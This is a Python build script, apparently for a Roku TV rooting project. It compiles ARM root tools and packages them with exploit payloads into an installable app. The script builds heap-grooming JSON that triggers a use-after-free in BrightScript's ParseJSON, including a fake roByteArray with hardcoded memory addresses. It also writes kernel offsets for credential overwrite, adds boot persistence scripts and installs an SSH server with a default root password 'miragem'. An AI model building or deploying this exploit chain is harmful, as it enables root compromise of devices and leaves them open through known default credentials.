#!/usr/bin/env python3
"""build_parsejson_app.py - compila os binarios do port ParseJSON UAF e empacota
o app Roku unificado (instalador ParseJSON/Ginga + manager) em
apps/miragem-roku/dist/miragem-roku.zip.

Uso:
  python3 tools/build_parsejson_app.py [--no-compile] [--out ZIP]
Variaveis: ARMEL_ROOT (default ../brightscript-re/armel-root).
Nao toca no brightscript-dump, no fluxo Ginga (payload/<id>/gx_bind.rld,
exploit/gx_bind.c, auto_root.py etc.) nem em firmware.
"""
import argparse, hashlib, json, os, shutil, subprocess, sys, zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
APP = os.path.join(ROOT, "apps", "miragem-roku")
BIN = os.path.join(APP, "bin")
SRC = os.path.join(ROOT, "exploit", "parsejson")
ARMEL_ROOT = os.environ.get("ARMEL_ROOT", os.path.join(os.path.dirname(ROOT), "brightscript-re", "armel-root"))

CC_FLAGS = [
    "-march=armv7-a", "-mfpu=vfpv3-d16", "-O2",
]


def toolchain():
    cc = os.path.join(ARMEL_ROOT, "usr", "bin", "arm-linux-gnueabi-gcc-14")
    if not os.path.isfile(cc):
        raise SystemExit("toolchain ausente: %s (defina ARMEL_ROOT)" % cc)
    env = dict(os.environ)
    env["LD_LIBRARY_PATH"] = os.path.join(ARMEL_ROOT, "usr", "lib", "x86_64-linux-gnu")
    base = [
        cc, "--sysroot=" + ARMEL_ROOT,
        "-B" + os.path.join(ARMEL_ROOT, "usr", "lib", "gcc-cross", "arm-linux-gnueabi", "14"),
        "-B" + os.path.join(ARMEL_ROOT, "usr", "libexec", "gcc-cross", "arm-linux-gnueabi", "14"),
    ] + CC_FLAGS
    return base, env


def compile_bins():
    os.makedirs(BIN, exist_ok=True)
    base, env = toolchain()
    static = [("rootagent_clean", "rootagent_clean.c"),
              ("sroot_tool", "sroot_tool.c"),
              ("srpatch", "srpatch_soft.c"),
              ("u501sh", "u501sh.c")]
    for out, src in static:
        cmd = base + ["-static", "-no-pie", "-o", os.path.join(BIN, out), os.path.join(SRC, src)]
        print("[cc]", os.path.basename(out))
        subprocess.run(cmd, env=env, check=True)
    cmd = base + ["-no-pie", "-o", os.path.join(BIN, "gx_bind_soft"), os.path.join(SRC, "gx_bind_local.c")]
    print("[cc] gx_bind_soft")
    subprocess.run(cmd, env=env, check=True)


def copy_asset(src, dst, mode=0o644):
    dst = os.path.join(BIN if os.path.dirname(dst) else APP, dst)
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    if not os.path.isfile(src):
        raise SystemExit("asset ausente: %s" % src)
    shutil.copyfile(src, dst)
    os.chmod(dst, mode)


def copy_bin(src, name, mode=0o755):
    dst = os.path.join(BIN, name)
    if not os.path.isfile(src):
        raise SystemExit("bin ausente: %s" % src)
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    shutil.copyfile(src, dst)
    os.chmod(dst, mode)


def md5(path):
    h = hashlib.md5()
    with open(path, "rb") as f:
        for b in iter(lambda: f.read(65536), b""):
            h.update(b)
    return h.hexdigest()


def json_escape_bytes(bs):
    out = bytearray()
    for b in bs:
        if b == 0x22:
            out += b'\\"'
        elif b == 0x5c:
            out += b'\\\\'
        elif b < 0x20:
            out += ("\\u%04x" % b).encode()
        elif b == 0x7f:
            out += b"\\u007f"
        else:
            out.append(b)
    return bytes(out)


def fake_robytearray(buf_base):
    import struct
    fake = struct.pack("<IIIIII",
                       0x43ea6680, 0x43ea6684, 0x43eaf440, 0x41414141,
                       0x42424242, 0x43eaffd8)
    fake += struct.pack("<I", buf_base)
    fake += struct.pack("<I", 0x20202020)
    fake += bytes([0xff, 0xff, 0xff])
    return fake


def make_groom(fake, n, long_len, decoy_len, key_prefix):
    def unique_long(i):
        tag = ("U%03d" % i).encode()
        return b"C" * (long_len - len(tag)) + tag
    parts = []
    for i in range(n - 1):
        k = ("%s%d" % (key_prefix, i)).encode()
        parts.append(b'"' + k + b'":"' + unique_long(i) + b'"')
    parts.append(b'"s":"ab"')
    parts.append(b'"s":1')
    parts.append(b'"a":""')
    for i in range(n - 1):
        k = ("%s%d" % (key_prefix, i)).encode()
        parts.append(b'"' + k + b'":1')
    parts.append(b'"x":"' + b"X" * decoy_len + b'"')
    parts.append(b'"d0":"' + b"D" * long_len + b'"')
    parts.append(b'"a":1')
    parts.append(b'"x":1')
    parts.append(b'"g":"' + json_escape_bytes(fake) + b'"')
    parts.append(b'"a":""')
    return b"{" + b",".join(parts) + b"}"


def stage_assets():
    os.makedirs(BIN, exist_ok=True)
    tools = os.path.join(ROOT, "tools")
    # payloads e helpers da TV
    copy_bin(os.path.join(tools, "miragemd.arm"), "miragemd", 0o755)
    copy_bin(os.path.join(tools, "miragem-privacy.arm"), "miragem-privacy", 0o755)
    copy_bin(os.path.join(tools, "mqfd.arm"), "mqfd", 0o755)
    copy_bin(os.path.join(tools, "ecp.arm"), "ecp", 0o755)
    copy_bin(os.path.join(tools, "fbserve.arm"), "fbserve", 0o755)
    copy_bin(os.path.join(tools, "zipapp_apply.sh"), "zipapp_apply.sh", 0o755)
    copy_bin(os.path.join(tools, "dlna_apply.sh"), "dlna_apply.sh", 0o755)
    copy_bin(os.path.join(tools, "apps.sh"), "apps.sh", 0o755)
    copy_bin(os.path.join(tools, "miragem_bootstrap.sh"), "miragem_bootstrap.sh", 0o755)
    copy_bin(os.path.join(tools, "roku_after_root.sh"), "after_root.sh", 0o755)
    # H536X validado (1.2.0): binarios/script antigos usados pelo app somente no alvo H536X default
    legacy_src = os.path.join(tools, "legacy_h536x")
    for lname, ldst in (("gx_bind_soft", "gx_bind_soft"), ("srpatch", "srpatch"),
                        ("sroot_tool", "sroot_tool"), ("roku_after_root.sh", "after_root.sh")):
        copy_bin(os.path.join(legacy_src, lname), os.path.join("legacy_h536x", ldst), 0o755)
    copy_bin(os.path.join(tools, "roku_detach_legacy.sh"), "detach.sh", 0o755)
    copy_bin(os.path.join(ROOT, "app", "manager.html"), "manager.html", 0o644)
    copy_bin(os.path.join(ROOT, "kernels.json"), "kernels.json", 0o644)
    # catalogo local de fallback: aceita apenas catalogo de apps (sem "tweaks" antigo)
    store_idx_src = os.path.join(ROOT, "store", "index.json")
    store_idx_dst = os.path.join(BIN, "store-index.json")
    try:
        cat = json.load(open(store_idx_src, encoding="utf-8"))
        apps_cat = cat.get("apps") if isinstance(cat, dict) else None
        old_tweaks = cat.get("tweaks") if isinstance(cat, dict) else None
        if not isinstance(apps_cat, list) or (old_tweaks is not None and len(old_tweaks) > 0):
            raise ValueError("catalogo nao e de apps ou ainda tem tweaks")
        shutil.copyfile(store_idx_src, store_idx_dst)
        os.chmod(store_idx_dst, 0o644)
    except Exception as e:
        print("aviso: store/index.json nao empacotado (%s)" % e)
        if os.path.exists(store_idx_dst):
            os.remove(store_idx_dst)
    copy_asset(os.path.join(ROOT, "brightscript_targets.json"), "targets.json", 0o644)
    copy_bin(os.path.join(ROOT, "brightscript_targets.json"), "targets.json", 0o644)
    # SSH (binarios musl estaticos do repo) + script + hash padrao 'miragem'
    ssh = os.path.join(ROOT, "tools", "ssh")
    for src, dst in [("dropbear.arm", "ssh_dropbear"), ("dropbearkey.arm", "ssh_dropbearkey"),
                     ("sftp-server.arm", "ssh_sftp-server"), ("scp.arm", "ssh_scp"),
                     ("cryptpw.arm", "ssh_cryptpw"), ("start_ssh.sh", "ssh_start.sh"),
                     ("neofetch.sh", "ssh_neofetch.sh")]:
        copy_bin(os.path.join(ssh, src), dst, 0o755)
    # shadow default (root:miragem) gerado no build; nao sobrescreve shadow existente na TV
    shadow = os.path.join(BIN, "ssh_shadow")
    if not os.path.isfile(shadow) or os.environ.get("MIRAGEM_REBUILD_SHADOW") == "1":
        try:
            h = subprocess.run(["openssl", "passwd", "-6", "-salt", "miragemsalt123456", "-stdin"],
                               input="miragem\n", capture_output=True, text=True, check=True).stdout.strip()
            with open(shadow, "w") as f:
                f.write("root:%s\n" % h)
            os.chmod(shadow, 0o600)
        except Exception as e:
            print("aviso: nao gerei ssh_shadow (%s); mantenha o existente" % e)
    # target.env/target.json por alvo (data/targets/) + default/latest em bin/
    kj = json.load(open(os.path.join(ROOT, "kernels.json")))
    targets = [x for x in (kj.get("targets") or []) if x.get("superroot")]
    data_targets = os.path.join(APP, "data", "targets")
    os.makedirs(data_targets, exist_ok=True)
    for oldf in os.listdir(data_targets):
        if oldf.endswith((".env", ".json")):
            os.remove(os.path.join(data_targets, oldf))
    v1_keys = ("_stext", "init_cred", "tcp_wmem_data", "__per_cpu_offset", "runqueues",
               "rq_curr", "rq_idle", "task_fs", "task_nsproxy", "task_real_cred", "task_cred",
               "fs_root", "mnt_namespace_root", "rb_erase", "current_chrooted",
               "page_offset", "task_size", "thread_size")
    v2_keys = ("ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops")

    def target_env_text(t):
        sr = t["superroot"]
        offs = t.get("offsets") or {}
        ver = t.get("ghostlock_version")
        if ver not in (1, 2):
            raise SystemExit("target %s sem ghostlock_version explicito (1 ou 2)" % t.get("id"))
        legacy = (t.get("id") == "h536x-15.0.4.5537" and t.get("kernel") == "4.9.118" and
                  "04E05537A" in str(t.get("build") or ""))
        if legacy and ver != 1:
            raise SystemExit("target legacy 15.0.4 exige ghostlock_version=1")
        if not legacy and ver != 2:
            raise SystemExit("target nao-legacy exige ghostlock_version=2")
        stamp_mode = None
        if ver == 2:
            stamp_mode = str(t.get("stamp_mode") or "v2").strip().lower()
            if stamp_mode not in ("classic", "v2"):
                raise SystemExit("target %s com stamp_mode invalido (use classic ou v2)" % t.get("id"))
        model_ids = t.get("model_ids")
        if not isinstance(model_ids, list) or not model_ids:
            raise SystemExit("target %s sem model_ids explicitos (modelo obrigatorio; OS/build nao bastam)" % t.get("id"))
        ids_clean = [str(x).strip().upper() for x in model_ids if str(x).strip()]
        if not ids_clean or any(x in ("?", "UNKNOWN", "GENERIC", "TODO") for x in ids_clean):
            raise SystemExit("target %s com model_ids invalido/generico" % t.get("id"))
        nums_clean = [str(x).strip().upper() for x in (t.get("model_numbers") or []) if str(x).strip()]
        names_clean = [str(x).strip().upper() for x in (t.get("model_names") or []) if str(x).strip()]
        hw_clean = [str(x).strip().upper() for x in (t.get("hw_models") or []) if str(x).strip()]
        h536x = ("H536X" in ids_clean or "PTV24G5YR2CP" in ids_clean or legacy)
        if h536x:
            if any(x in ("G000X", "E450AC58R") for x in ids_clean + nums_clean + names_clean + hw_clean):
                raise SystemExit("target H536X nao pode incluir G000X/E450AC58R (hardware incompativel)")
            for req in ("H536X", "PTV24G5YR2CP"):
                if req not in ids_clean:
                    raise SystemExit("target H536X sem model_id obrigatorio %s" % req)
            if "H536X" not in nums_clean or "PTV24G5YR2CP" not in names_clean:
                raise SystemExit("target H536X exige model_numbers=H536X + model_names=PTV24G5YR2CP (H000X sozinho nao valida)")
        if "H000X" in ids_clean:
            raise SystemExit("model_ids nao pode usar H000X generico (use hw_models; H000X sozinho nao valida)")
        lines = [
            "format=1",
            "id=%s" % t.get("id", ""),
            "ghostlock_version=%d" % ver,
        ]
        if ver == 2:
            lines.append("stamp_mode=%s" % stamp_mode)
        lines += [
            "model=%s" % t.get("model", ""),
            "model_ids=%s" % ",".join(ids_clean),
            "model_numbers=%s" % ",".join(nums_clean),
            "model_names=%s" % ",".join(names_clean),
            "hw_models=%s" % ",".join(hw_clean),
            "os=%s" % t.get("os", ""),
            "build=%s" % t.get("build", ""),
            "build_suffix=%s" % (t.get("build_suffix") or (t.get("build", "").split(".", 1)[1] if "." in t.get("build", "") else t.get("build", ""))),
            "kernel=%s" % t.get("kernel", ""),
            "arch=%s" % t.get("arch", ""),
            "supported=1",
            "lock_optional=%d" % (1 if sr.get("lock_optional") else 0),
            "lock=%s" % sr.get("grsec_lock", ""),
            "grsec_block=%s" % sr.get("grsec_block", ""),
            "grsec_lock=%s" % sr.get("grsec_lock", ""),
        ]
        keys = v1_keys if ver == 1 else v1_keys + v2_keys
        for k in keys:
            if k not in offs:
                raise SystemExit("target %s sem offset %s" % (t.get("id"), k))
            lines.append("%s=%s" % (k, offs[k]))
        if ver == 1:
            for k in v2_keys:
                if k in offs:
                    raise SystemExit("target legacy %s com campo v2 %s" % (t.get("id"), k))
        lines.append("apply=%s" % ",".join(sr.get("apply") or []))
        lines.append("left_enabled=%s" % ",".join(sr.get("left_enabled") or []))
        for name, off in (sr.get("flags") or {}).items():
            lines.append("flag.%s=%s" % (name, off))
        return "\n".join(lines) + "\n"

    if targets:
        for t in targets:
            tid = t.get("id", "")
            with open(os.path.join(data_targets, tid + ".env"), "w") as f:
                f.write(target_env_text(t))
            os.chmod(os.path.join(data_targets, tid + ".env"), 0o644)
            with open(os.path.join(data_targets, tid + ".json"), "w") as f:
                json.dump(t, f, indent=2, ensure_ascii=False)
                f.write("\n")
            os.chmod(os.path.join(data_targets, tid + ".json"), 0o644)
        # default/latest explicito em kernels.json (fallback: ultimo alvo com superroot)
        wanted = kj.get("default_target")
        t = next((x for x in targets if x.get("id") == wanted), None) or targets[-1]
        with open(os.path.join(BIN, "target.env"), "w") as f:
            f.write(target_env_text(t))
        os.chmod(os.path.join(BIN, "target.env"), 0o644)
        with open(os.path.join(BIN, "target.json"), "w") as f:
            json.dump(t, f, indent=2, ensure_ascii=False)
            f.write("\n")
        os.chmod(os.path.join(BIN, "target.json"), 0o644)
        print("target default:", t.get("id"), "ghostlock_version=", t.get("ghostlock_version"))
    # payload JSON (groom N) por alvo ParseJSON; app le pkg:/parsejson_payload.hex
    bt = json.load(open(os.path.join(ROOT, "brightscript_targets.json")))
    tgt = bt["targets"][0]
    for btx in bt.get("targets", []):
        mids = btx.get("model_ids")
        if not isinstance(mids, list) or not mids:
            raise SystemExit("brightscript_targets: alvo %s sem model_ids explicitos" % btx.get("id"))
        mids_u = [str(x).strip().upper() for x in mids]
        nums_u = [str(x).strip().upper() for x in (btx.get("model_numbers") or [])]
        names_u = [str(x).strip().upper() for x in (btx.get("model_names") or [])]
        if any(x in ("G000X", "E450AC58R") for x in mids_u + nums_u + names_u):
            raise SystemExit("brightscript_targets: alvo %s nao pode incluir G000X/E450AC58R" % btx.get("id"))
        if "H000X" in mids_u:
            raise SystemExit("brightscript_targets: alvo %s nao pode usar H000X generico em model_ids" % btx.get("id"))
        if ("H536X" in mids_u or btx.get("id") == "h536x-15.0.4.5537-parsejson"):
            for req in ("H536X", "PTV24G5YR2CP"):
                if req not in mids_u:
                    raise SystemExit("brightscript_targets: alvo H536X sem model_id %s" % req)
            if "H536X" not in nums_u or "PTV24G5YR2CP" not in names_u:
                raise SystemExit("brightscript_targets: alvo H536X exige model_numbers/model_names especificos")
    g = tgt.get("groom") or {}
    fake = fake_robytearray(int(tgt["libbrightscript"]["fake_buf_base"], 16))
    src = make_groom(fake, int(g.get("n", 256)), int(g.get("long_len", 30)),
                     int(g.get("decoy_len", 40)), g.get("key_prefix", "k"))
    with open(os.path.join(APP, "parsejson_payload.hex"), "w") as f:
        f.write(src.hex())
    print("payload parsejson:", len(src), "bytes json /", len(src) * 2, "hex")
    # payloads da descoberta dinamica em runtime (sem brightscript_targets.json):
    # 1) discovery_class.json: p11b sem o ultimo "a":"" (leak classHigh3 sem deixar
    #    objeto fake referenciado no AA => teardown limpo)
    k3 = b"q" * 34; k5 = b"r" * 82
    p11_parts = [
        b'"a":0', b'"d0":0', b'"' + k3 + b'":0', b'"x4":0',
        b'"' + k5 + b'":0', b'"d1":0',
        b'"d0":"' + b"A" * 30 + b'"', b'"a":""',
        b'"d1":"' + b"B" * 30 + b'"', b'"a":1',
        b'"' + b"k" * 1200 + b'":1',
        b'"d0":1', b'"d0":"ABCDEFG"', b'"d1":"' + b"A" * 13 + b'"',
    ]
    p11 = b"{" + b",".join(p11_parts) + b"}"
    # 2) discovery_split.json: split-UAF com drain N=1024; bigkey com marker 8 '#' e
    #    valor final "ABCDEFG"; o BRS depois aloca 32 roByteArrays de 16 B (rdata)
    #    para capturar o remainder R e formar o fake roString reutilizavel.
    n_drain = 1024
    drain = b",".join(b'"k%d":"V%07d"' % (i, i) for i in range(n_drain))
    split_parts = [
        b'"a":0', b'"d0":0', b'"' + k3 + b'":0', b'"x4":0',
        b'"' + k5 + b'":0', b'"d1":0',
        b'"d0":"' + b"A" * 30 + b'"', b'"a":""',
        b'"d1":"' + b"B" * 30 + b'"', b'"a":1',
        b'"' + b"k" * 1150 + b"########" + b"k" * 42 + b'":1',
        b'"a":""', b'"d0":1', b'"d0":"ABCDEFG"',
    ]
    split_tpl = b"{" + drain + b"," + b",".join(split_parts) + b"}"
    # 3) templates de full-overwrite do fake roByteArray com namespaces de chaves
    #    frescos (lib e libc) e placeholder FAKEPLACEHOLDER00.
    def make_groom_tpl(prefix, s_key, x_key, a_key, d0_key, g_key, n=256):
        def unique_long(i):
            tag = ("U%03d" % i).encode()
            return b"C" * (30 - len(tag)) + tag
        parts = []
        for i in range(n - 1):
            parts.append(b'"' + (prefix + str(i)).encode() + b'":"' + unique_long(i) + b'"')
        parts.append(b'"' + s_key + b'":"ab"')
        parts.append(b'"' + s_key + b'":1')
        parts.append(b'"' + a_key + b'":""')
        for i in range(n - 1):
            parts.append(b'"' + (prefix + str(i)).encode() + b'":1')
        parts.append(b'"' + x_key + b'":"' + b"Y" * 40 + b'"')
        parts.append(b'"' + d0_key + b'":"' + b"D" * 30 + b'"')
        parts.append(b'"' + a_key + b'":1')
        parts.append(b'"' + x_key + b'":1')
        parts.append(b'"' + g_key + b'":"FAKEPLACEHOLDER00"')
        parts.append(b'"' + a_key + b'":""')
        return b"{" + b",".join(parts) + b"}"
    fake_lib = make_groom_tpl("j", b"q", b"y", b"b", b"e0", b"h")
    fake_libc = make_groom_tpl("v", b"m", b"n", b"p", b"f0", b"u")
    for fn, data in [("discovery_class.json", p11), ("discovery_split.json", split_tpl),
                     ("discovery_fake_lib.json", fake_lib), ("discovery_fake_libc.json", fake_libc)]:
        with open(os.path.join(APP, fn), "wb") as f:
            f.write(data)
    for oldf in ("discovery_class.hex", "discovery_domain.hex"):
        op = os.path.join(APP, oldf)
        if os.path.exists(op):
            os.remove(op)
    print("payload discovery:", len(p11), len(split_tpl), len(fake_lib), len(fake_libc), "bytes")


def build_zip(out):
    files = []
    for rel in ["manifest", "config.json", "source/main.brs", "parsejson_payload.hex", "discovery_class.json", "discovery_split.json", "discovery_fake_lib.json", "discovery_fake_libc.json", "targets.json"]:
        p = os.path.join(APP, rel)
        if os.path.isfile(p):
            files.append((p, rel, 0o644))
    for sub in ["components", "images"]:
        base = os.path.join(APP, sub)
        for dp, dns, fns in os.walk(base):
            dns.sort(); fns.sort()
            for fn in fns:
                p = os.path.join(dp, fn)
                rel = os.path.relpath(p, APP)
                files.append((p, rel, 0o644))
    # bin/: binarios executaveis, scripts 755, dados 644
    for dp, dns, fns in os.walk(BIN):
        dns.sort(); fns.sort()
        for fn in fns:
            p = os.path.join(dp, fn)
            rel = os.path.relpath(p, APP)
            mode = 0o755 if ("." not in fn or fn.endswith(".sh")) else 0o644
            files.append((p, rel, mode))
    # data/: scripts do root persistente V2 (fora de bin/ para manter o bundle
    # de persistencia com os mesmos 30 arquivos do root_persist.sh/PC).
    tools_dir = os.path.join(ROOT, "tools")
    for src_name in ("root_persist_tv.sh", "root_persist_boot.sh", "root_persist_restore_hook.sh"):
        p = os.path.join(tools_dir, src_name)
        if os.path.isfile(p):
            files.append((p, "data/" + src_name, 0o755))
    # data/targets/: target.env/target.json por alvo (persistencia escolhe pelo kernel/build)
    data_targets = os.path.join(APP, "data", "targets")
    if os.path.isdir(data_targets):
        for fn in sorted(os.listdir(data_targets)):
            if not fn.endswith((".env", ".json")):
                continue
            p = os.path.join(data_targets, fn)
            if os.path.isfile(p):
                files.append((p, "data/targets/" + fn, 0o644))
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        for p, rel, mode in files:
            data = open(p, "rb").read()
            zi = zipfile.ZipInfo(rel, date_time=(2026, 12, 20, 0, 0, 0))
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.create_system = 3
            zi.external_attr = ((0o100000 | mode) << 16)
            z.writestr(zi, data)
    print("zip:", out, os.path.getsize(out), "bytes md5", md5(out), len(files), "arquivos")
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--no-compile", action="store_true")
    ap.add_argument("--out", default=os.path.join(APP, "dist", "miragem-roku.zip"))
    args = ap.parse_args()
    if not args.no_compile:
        compile_bins()
    stage_assets()
    build_zip(args.out)


if __name__ == "__main__":
    main()
